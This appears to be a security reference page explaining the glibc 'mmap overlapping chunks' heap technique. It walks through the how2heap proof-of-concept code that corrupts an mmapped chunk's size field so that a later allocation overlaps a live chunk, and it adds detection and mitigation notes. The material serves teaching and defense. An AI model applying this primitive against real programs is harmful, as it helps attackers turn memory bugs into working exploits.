# mmap overlapping chunks

> Corrupting the size field of an mmap-backed glibc chunk so a later allocation overlaps a still-live mmapped chunk, giving an attacker-controlled view over another object.

## Mechanism

Very large requests (above `mp_.mmap_threshold`) are not served from the main heap. glibc's `malloc` satisfies them with a fresh `mmap()` region of their own, and the returned chunk carries the `IS_MMAPPED` bit (value `2`) in its `size` field. When such a chunk is `free`d, glibc does not put it on a bin; it calls `munmap_chunk()`, which uses the chunk's `prev_size` and `size` to compute the base address and length to hand back to `munmap()`.

!!! note
    The exploited invariant is that an mmapped chunk's `size` field is *trusted* to describe exactly the region returned by the original `mmap()`. `munmap_chunk()` does only a weak page-alignment sanity check; it never confirms that the size still matches the real mapping. By overwriting the `size` of one mmapped chunk to span itself *and* an adjacent mmapped chunk, the subsequent `free` `munmap`s **both** regions in a single call. The address space is now free, so a fresh large allocation is `mmap`ed back over the same range and ends up overlapping memory that the program still treats as a live object.

## Walkthrough

This is the glibc 2.31 how2heap proof of concept `mmap_overlapping_chunks.c`. Three mmapped chunks of `0x100000` are allocated; mmapped regions are placed adjacently below libc, so chunk 3 sits just below chunk 2.

```c
// Allocate three extremely large heap chunks of size 0x100000
uint64_t *mmap_chunk_1 = malloc(0x100000);
uint64_t *mmap_chunk_2 = malloc(0x100000);
uint64_t *mmap_chunk_3 = malloc(0x100000);
```

The size word lives one `uint64_t` before the user data; the `IS_MMAPPED` flag is bit 1 (`2`). The PoC rewrites chunk 3's size to cover chunk 2 as well, re-setting the mmap flag:

```c
// mmap_chunk_3[-1] is the size field, mmap_chunk_3[-2] is prev_size
mmap_chunk_3[-1] = (0xFFFFFFFFFFFFFFFD & mmap_chunk_3[-1])
                 + (0xFFFFFFFFFFFFFFFD & mmap_chunk_2[-1]) | 2;
```

Freeing chunk 3 now `munmap`s the combined region (chunks 2 and 3). A new `malloc(0x300000)` is then served from the freed address space and overlaps where chunk 2 used to be:

```c
free(mmap_chunk_3);                     // munmaps chunk_2 AND chunk_3
uint64_t *overlapping_chunk = malloc(0x300000);
int distance = mmap_chunk_2 - overlapping_chunk;
overlapping_chunk[distance] = 0x1122334455667788;
assert(mmap_chunk_2[0] == overlapping_chunk[distance]);  // overlap confirmed
```

??? example "Expected output (abridged)"
    ```
    This is performing an overlapping chunk attack but on extremely large chunks (mmap chunks).
    Extremely large chunks are special because they are allocated in their own mmaped section
    of memory, instead of being put onto the normal heap.
    =======================================================
    Allocating three extremely large heap chunks of size 0x100000

    The first mmap chunk goes directly above LibC: 0x...
    The second mmap chunk goes below LibC: 0x...
    The third mmap chunk goes below the second mmap chunk: 0x...

    Prev Size of third mmap chunk: 0x0
    Size of third mmap chunk: 0x101002

    Change the size of the third mmap chunk to overlap with the second mmap chunk
    Free the third mmap chunk, which munmaps the second and third chunks
    Boom! The new chunk has been overlapped with a previous mmaped chunk
    ```

!!! warning
    This requires a write into the size field of an mmapped chunk *before* it is freed (e.g. an underflow/overflow from an adjacent controlled buffer). It also depends on the predictable, contiguous placement of consecutive mmappings; ASLR randomizes the base but the relative ordering of adjacent large mmaps is what the attack relies on.

## Detection

- A `munmap_chunk()` whose computed length does not match a known VMA size, observable under a hardened allocator or with page-table tracing.
- Wildly inconsistent `size` vs. real mapping length for `IS_MMAPPED` chunks during heap dumps.

## Mitigation

- glibc's `munmap_chunk()` already checks page alignment of the base/size; harden by validating the chunk size against the originally recorded mapping length.
- Prevent the precondition: stop the linear overflow/underflow that lets the attacker reach an mmapped chunk's metadata.
- Allocator hardening that stores mmap chunk lengths out-of-band (not in the in-band `size` field) removes the trusted-size assumption entirely.

## References

- [shellphish/how2heap — glibc_2.31/mmap_overlapping_chunks.c](https://github.com/shellphish/how2heap/blob/master/glibc_2.31/mmap_overlapping_chunks.c)
- [shellphish/how2heap — README](https://github.com/shellphish/how2heap/blob/master/README.md)
